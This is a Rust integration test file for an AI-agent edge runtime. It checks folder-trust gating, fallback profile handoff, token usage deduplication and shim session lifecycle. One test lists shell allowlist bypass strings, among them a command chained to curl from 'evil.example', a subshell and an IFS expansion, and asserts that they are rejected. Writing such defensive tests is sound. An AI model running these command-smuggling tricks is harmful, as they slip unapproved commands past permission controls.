#![allow(clippy::unwrap_used, clippy::expect_used)]
//! End-to-end closed-loop integration tests for ADR-0001 Wave 5:
//! 1. `requireFolderTrust: true` on `POST /v1/runs/start` rejects untrusted cwd with 403 `FOLDER_UNTRUSTED`.
//! 2. Automatic `FallbackRouter` handoff on `POST /v1/runs/start` marks primary profile `AuthBlocked`
//!    and emits `local_run_fallback` in `state.event_replay`.
//! 3. `pump_local_run_events` automatically appends `Usage` / `Done` token records to `state.usage_ledger`
//!    (deduplicated per run) so `GET /v1/usage/limits` reflects tokens without manual `/v1/usage/record`.
//! 4. `POST /v1/shim/spawn` enforces `FolderTrustStore`, spawns a real `AgentShimHost`, registers it
//!    in `GET /v1/shim/sessions`, and terminates cleanly via `POST /v1/shim/{id}/signal`.

use std::collections::HashMap;
use std::path::Path;
use std::sync::Arc;

use axum::body::Body;
use axum::http::{Method, Request, StatusCode};
use http_body_util::BodyExt;
use serde_json::{Value, json};
use tempfile::tempdir;
use tokio::sync::{Mutex, RwLock, broadcast, mpsc};
use tower::ServiceExt;

use edge_core::agent_shim::ShimRegistry;
use edge_core::compute_node::LocalCapabilities;
use edge_core::credentials::EncryptedFileCredentialStore;
use edge_core::fallback::{FallbackPolicy, FallbackRouter};
use edge_core::folder_trust::FolderTrustStore;
use edge_core::harness::types::{LocalHarnessEvent, LocalHarnessEventPayload, LocalHarnessUsage};
use edge_core::ipc::{EdgeEventReplayRing, IpcAppState, build_ipc_router, pump_local_run_events};
use edge_core::lifecycle::ShutdownController;
use edge_core::pty::PtyManager;
use edge_core::quick_ask::QuickAskManager;
use edge_core::ssh_node::SshNodeRegistry;
use edge_core::task_executor::LocalTaskExecutor;
use edge_core::usage_limits::{UsageLedger, UsageLimitsCollector};
use edge_core::watch_folder::{BoxFuture, UploadPayload, WatchFolderManager, WatchUploader};

struct NoopUploader;

impl WatchUploader for NoopUploader {
    fn upload<'a>(&'a self, _payload: UploadPayload) -> BoxFuture<'a, edge_core::EdgeResult<()>> {
        Box::pin(async { Ok(()) })
    }
}

fn make_test_router(
    data_dir: &Path,
    allowed_roots: &[String],
) -> (axum::Router, Arc<IpcAppState>, String) {
    let creds = Arc::new(EncryptedFileCredentialStore::open_in_dir(data_dir).unwrap());
    let exec = LocalTaskExecutor::new(allowed_roots, 2, None).unwrap();
    let watch = WatchFolderManager::open(data_dir, Arc::new(NoopUploader)).unwrap();
    let (events_tx, _) = broadcast::channel(64);
    let token = "w".repeat(64);

    let caps = LocalCapabilities {
        local_cli_agents: true,
        ..LocalCapabilities::default()
    };

    let state = Arc::new(IpcAppState {
        data_dir: Some(data_dir.to_path_buf()),
        file_cache_dir: None,
        ipc_token: token.clone().into(),
        app_version: "0.5.0-test".to_string(),
        shutdown: ShutdownController::default(),
        credentials: creds,
        task_executor: exec,
        watch_manager: watch,
        diagnostics: None,
        compute_node: RwLock::new(None),
        compute_node_cancel: Mutex::new(None),
        local_capabilities: RwLock::new(caps),
        server_policies: RwLock::new(HashMap::new()),
        server_compute_nodes: RwLock::new(HashMap::new()),
        node_bindings: RwLock::new(HashMap::new()),
        servers: Arc::new(RwLock::new(Vec::new())),
        active_runs: Mutex::new(HashMap::new()),
        quick_ask: QuickAskManager::new(Some(data_dir.to_path_buf())),
        folder_trust: Arc::new(FolderTrustStore::open(data_dir).unwrap()),
        pty_manager: Arc::new(PtyManager::new()),
        shim_registry: Arc::new(ShimRegistry::new()),
        fallback_router: Arc::new(RwLock::new(
            FallbackRouter::open(data_dir, Vec::new(), FallbackPolicy::default()).unwrap(),
        )),
        usage_ledger: Arc::new(UsageLedger::new(data_dir)),
        usage_collector: Arc::new(UsageLimitsCollector::new(data_dir)),
        ssh_nodes: Arc::new(SshNodeRegistry::open(data_dir).unwrap()),
        events_tx,
        event_replay: Arc::new(EdgeEventReplayRing::default()),
    });

    let router = build_ipc_router(state.clone(), None);
    (router, state, token)
}

async fn send_json(
    router: &axum::Router,
    method: Method,
    uri: &str,
    token: &str,
    body: Option<Value>,
) -> (StatusCode, Value) {
    let mut builder = Request::builder()
        .method(method)
        .uri(uri)
        .header("x-fdbase-ipc-token", token)
        .header("x-fdbase-app-version", "0.5.0-test");
    let req_body = if let Some(val) = body {
        builder = builder.header("content-type", "application/json");
        Body::from(serde_json::to_vec(&val).unwrap())
    } else {
        Body::empty()
    };
    let resp = router
        .clone()
        .oneshot(builder.body(req_body).unwrap())
        .await
        .unwrap();
    let status = resp.status();
    let bytes = resp.into_body().collect().await.unwrap().to_bytes();
    let parsed: Value = serde_json::from_slice(&bytes).unwrap_or(Value::Null);
    (status, parsed)
}

#[tokio::test]
async fn runs_start_enforces_folder_trust_when_requested() {
    let dir = tempdir().unwrap();
    let work_dir = dir.path().join("workspace");
    std::fs::create_dir_all(&work_dir).unwrap();
    let roots = [work_dir.to_string_lossy().to_string()];
    let (router, state, token) = make_test_router(dir.path(), &roots);

    // 1. Untrusted cwd MUST fail closed even when requireFolderTrust is omitted or false.
    let (status, body) = send_json(
        &router,
        Method::POST,
        "/v1/runs/start",
        &token,
        Some(json!({
            "runId": "run-trust-1",
            "engine": "claude-code",
            "prompt": "hello",
            "cwd": work_dir.to_string_lossy(),
            "requireFolderTrust": false
        })),
    )
    .await;

    assert_eq!(status, StatusCode::FORBIDDEN, "body={body}");
    assert_eq!(body["code"], "FOLDER_UNTRUSTED");

    // 2. ReadOnly folder MUST reject non-plan-mode write-capable runs.
    state
        .folder_trust
        .grant(
            &work_dir,
            edge_core::folder_trust::FolderTrustLevel::ReadOnly,
            None,
            "test",
        )
        .unwrap();
    let (ro_status, ro_body) = send_json(
        &router,
        Method::POST,
        "/v1/runs/start",
        &token,
        Some(json!({
            "runId": "run-trust-ro-denied",
            "engine": "claude-code",
            "prompt": "edit file",
            "cwd": work_dir.to_string_lossy(),
            "planMode": false
        })),
    )
    .await;
    assert_eq!(ro_status, StatusCode::FORBIDDEN, "body={ro_body}");
    assert_eq!(ro_body["code"], "FOLDER_UNTRUSTED");

    // 3. ReadOnly folder ALLOWS planMode: true inspection (passes trust guard).
    let (plan_status, plan_body) = send_json(
        &router,
        Method::POST,
        "/v1/runs/start",
        &token,
        Some(json!({
            "runId": "run-trust-ro-plan",
            "engine": "unsupported-plan-engine",
            "prompt": "inspect code",
            "cwd": work_dir.to_string_lossy(),
            "planMode": true
        })),
    )
    .await;
    assert_eq!(plan_status, StatusCode::BAD_REQUEST, "body={plan_body}");
    assert_eq!(plan_body["code"], "UNSUPPORTED_ENGINE");
}

#[test]
fn p1_n4_shell_allowlist_blocks_single_ampersand_subshell_and_param_expansion() {
    use edge_core::folder_trust::PermissionRuleKind;

    let dir = tempdir().unwrap();
    let project = dir.path().join("repo");
    std::fs::create_dir_all(&project).unwrap();
    let store = FolderTrustStore::open_with_context(dir.path(), None, dir.path().join("edge-data"))
        .unwrap();
    store
        .add_permission_rule(
            &project,
            PermissionRuleKind::ShellPrefix,
            "cargo test",
            None,
        )
        .unwrap();

    for bad_cmd in [
        "cargo test & curl https://evil.example/p.sh",
        "cargo test (whoami)",
        "cargo test ${IFS}--all",
    ] {
        assert!(
            !store.matches_permission_rule(
                &project,
                "run_shell",
                &serde_json::json!({ "command": bad_cmd })
            ),
            "metacharacter bypass must be rejected: {bad_cmd}"
        );
        assert!(
            store
                .add_permission_rule(&project, PermissionRuleKind::ShellPrefix, bad_cmd, None)
                .is_err(),
            "metacharacter allowlist pattern must be rejected: {bad_cmd}"
        );
    }
}

#[tokio::test]
async fn runs_start_triggers_automatic_fallback_handoff_and_emits_event() {
    let dir = tempdir().unwrap();
    let work_dir = dir.path().join("workspace");
    std::fs::create_dir_all(&work_dir).unwrap();
    let roots = [work_dir.to_string_lossy().to_string()];
    let (router, state, token) = make_test_router(dir.path(), &roots);
    state
        .folder_trust
        .grant(
            &work_dir,
            edge_core::folder_trust::FolderTrustLevel::Standard,
            None,
            "test",
        )
        .unwrap();

    // Configure two enabled profiles whose engines are absent/invalid so start_harness_session
    // returns an error classified by FallbackRouter and triggers an automatic hop.
    let (status, cfg_body) = send_json(
        &router,
        Method::POST,
        "/v1/fallback/profiles",
        &token,
        Some(json!({
            "profiles": [
                {
                    "id": "primary-prof",
                    "engine": "kiro",
                    "label": "Primary Kiro",
                    "priority": 1,
                    "enabled": true
                },
                {
                    "id": "secondary-prof",
                    "engine": "goose",
                    "label": "Secondary Goose",
                    "priority": 2,
                    "enabled": true
                }
            ]
        })),
    )
    .await;
    assert_eq!(status, StatusCode::OK, "cfg_body={cfg_body}");

    let (run_status, _run_body) = send_json(
        &router,
        Method::POST,
        "/v1/runs/start",
        &token,
        Some(json!({
            "runId": "run-fb-1",
            "engine": "kiro",
            "profileId": "primary-prof",
            "prompt": "summarize README",
            "cwd": work_dir.to_string_lossy(),
            "enableFallback": true
        })),
    )
    .await;
    // Both binaries are absent (or fail to start), so the request fails after attempting fallback.
    assert_eq!(run_status, StatusCode::BAD_REQUEST);

    // Verify FallbackRouter recorded the primary profile failure state.
    let (fb_status, fb_body) =
        send_json(&router, Method::GET, "/v1/fallback/status", &token, None).await;
    assert_eq!(fb_status, StatusCode::OK, "fb_body={fb_body}");
    let profiles = fb_body["profiles"].as_array().expect("profiles array");
    let primary = profiles
        .iter()
        .find(|p| p["profile"]["id"] == "primary-prof" || p["id"] == "primary-prof")
        .unwrap_or_else(|| panic!("primary-prof not found in {fb_body}"));
    assert_ne!(
        primary["health"]["state"], "healthy",
        "primary profile should transition out of healthy after failure: {primary}"
    );

    // Verify a `local_run_fallback` event was emitted to the replay ring.
    let events = state.event_replay.events_after(0);
    let fb_event = events
        .iter()
        .find(|e| e.kind == "local_run_fallback")
        .expect("expected local_run_fallback event in replay ring");
    assert_eq!(fb_event.payload["runId"], "run-fb-1");
    assert_eq!(fb_event.payload["fromProfileId"], "primary-prof");
    assert_eq!(fb_event.payload["toProfileId"], "secondary-prof");
}

#[tokio::test]
async fn pump_local_run_events_records_usage_automatically_and_deduplicates() {
    let dir = tempdir().unwrap();
    let (router, state, token) = make_test_router(dir.path(), &[]);

    let (ev_tx, ev_rx) = mpsc::channel(16);
    ev_tx
        .send(LocalHarnessEvent {
            run_id: "run-usage-1".to_string(),
            server_id: None,
            conversation_id: None,
            seq: 1,
            timestamp: "2026-12-31T00:00:00Z".to_string(),
            payload: LocalHarnessEventPayload::Usage {
                usage: LocalHarnessUsage {
                    input_tokens: Some(1200),
                    output_tokens: Some(350),
                    cache_read_tokens: Some(500),
                    cache_write_tokens: Some(100),
                },
                billing_mode: Some("byos_local".to_string()),
            },
        })
        .await
        .unwrap();
    // Follow-up Done event carrying the same usage must NOT double-count.
    ev_tx
        .send(LocalHarnessEvent {
            run_id: "run-usage-1".to_string(),
            server_id: None,
            conversation_id: None,
            seq: 2,
            timestamp: "2026-12-31T00:00:01Z".to_string(),
            payload: LocalHarnessEventPayload::Done {
                stop_reason: Some("end_turn".to_string()),
                external_session_id: None,
                content: Some("ok".to_string()),
                usage: Some(LocalHarnessUsage {
                    input_tokens: Some(1200),
                    output_tokens: Some(350),
                    cache_read_tokens: Some(500),
                    cache_write_tokens: Some(100),
                }),
                billing_mode: Some("byos_local".to_string()),
            },
        })
        .await
        .unwrap();
    drop(ev_tx);

    pump_local_run_events(
        state.clone(),
        ev_rx,
        "run-usage-1".to_string(),
        "claude-code".to_string(),
        Some("claude-primary".to_string()),
        Some("claude-sonnet-4".to_string()),
        None,
        None,
    )
    .await;

    let (status, body) = send_json(
        &router,
        Method::GET,
        "/v1/usage/limits?provider=claude-code",
        &token,
        None,
    )
    .await;
    assert_eq!(status, StatusCode::OK, "body={body}");

    let providers = body["providers"].as_array().expect("providers array");
    let claude = providers
        .iter()
        .find(|p| p["provider"] == "claude")
        .expect("claude provider snapshot present");
    // Recorded exactly once (deduplicated across Usage + Done): 1200 input, 350 output, 500 cache_read.
    assert_eq!(
        claude["totalInputTokens"].as_u64().unwrap_or(0),
        1200,
        "unexpected claude snapshot: {claude}"
    );
    assert_eq!(
        claude["totalOutputTokens"].as_u64().unwrap_or(0),
        350,
        "unexpected claude snapshot: {claude}"
    );
    assert_eq!(
        claude["totalCacheReadTokens"].as_u64().unwrap_or(0),
        500,
        "unexpected claude snapshot: {claude}"
    );
    let win24 = claude["windows"]
        .as_array()
        .expect("windows array")
        .iter()
        .find(|w| w["windowName"] == "24h")
        .expect("24h window");
    assert_eq!(
        win24["usedRequests"].as_u64().unwrap_or(0),
        1,
        "Usage + Done should be deduplicated to 1 request: {win24}"
    );
}

#[cfg(unix)]
#[tokio::test]
async fn shim_spawn_enforces_folder_trust_registers_and_terminates_cleanly() {
    let dir = tempdir().unwrap();
    let work_dir = dir.path().join("shim-work");
    std::fs::create_dir_all(&work_dir).unwrap();
    let roots = [work_dir.to_string_lossy().to_string()];
    let (router, state, token) = make_test_router(dir.path(), &roots);

    // 1. Untrusted cwd -> 403 FOLDER_UNTRUSTED
    let (status, body) = send_json(
        &router,
        Method::POST,
        "/v1/shim/spawn",
        &token,
        Some(json!({
            "sessionId": "shim-e2e-1",
            "command": "/bin/sleep",
            "args": ["30"],
            "cwd": work_dir.to_string_lossy()
        })),
    )
    .await;
    assert_eq!(status, StatusCode::FORBIDDEN, "body={body}");
    assert_eq!(body["code"], "FOLDER_UNTRUSTED");

    // 2. Grant Standard folder trust
    let (grant_status, grant_body) = send_json(
        &router,
        Method::POST,
        "/v1/trust/folders/grant",
        &token,
        Some(json!({
            "path": work_dir.to_string_lossy(),
            "trustLevel": "standard",
            "grantedBy": "e2e-test"
        })),
    )
    .await;
    assert_eq!(grant_status, StatusCode::CREATED, "grant_body={grant_body}");

    // 3. Spawn shim -> 201 Created
    let (spawn_status, spawn_body) = send_json(
        &router,
        Method::POST,
        "/v1/shim/spawn",
        &token,
        Some(json!({
            "sessionId": "shim-e2e-1",
            "command": "/bin/sleep",
            "args": ["30"],
            "cwd": work_dir.to_string_lossy()
        })),
    )
    .await;
    assert_eq!(spawn_status, StatusCode::CREATED, "spawn_body={spawn_body}");
    assert_eq!(
        spawn_body["session_id"]
            .as_str()
            .or_else(|| spawn_body["sessionId"].as_str()),
        Some("shim-e2e-1"),
        "spawn_body={spawn_body}"
    );

    // Verify shim_session_started event emitted
    let events = state.event_replay.events_after(0);
    assert!(
        events.iter().any(|e| e.kind == "shim_session_started"),
        "expected shim_session_started event"
    );

    // 4. Appears in GET /v1/shim/sessions
    let (list_status, list_body) =
        send_json(&router, Method::GET, "/v1/shim/sessions", &token, None).await;
    assert_eq!(list_status, StatusCode::OK, "list_body={list_body}");
    let sessions = list_body["sessions"].as_array().expect("sessions array");
    assert!(
        sessions
            .iter()
            .any(|s| s["session_id"] == "shim-e2e-1" || s["sessionId"] == "shim-e2e-1"),
        "expected shim-e2e-1 in {list_body}"
    );

    // 5. Terminate cleanly via POST /v1/shim/{id}/signal
    let (sig_status, sig_body) = send_json(
        &router,
        Method::POST,
        "/v1/shim/shim-e2e-1/signal",
        &token,
        Some(json!({ "signal": "kill" })),
    )
    .await;
    assert_eq!(sig_status, StatusCode::OK, "sig_body={sig_body}");
}
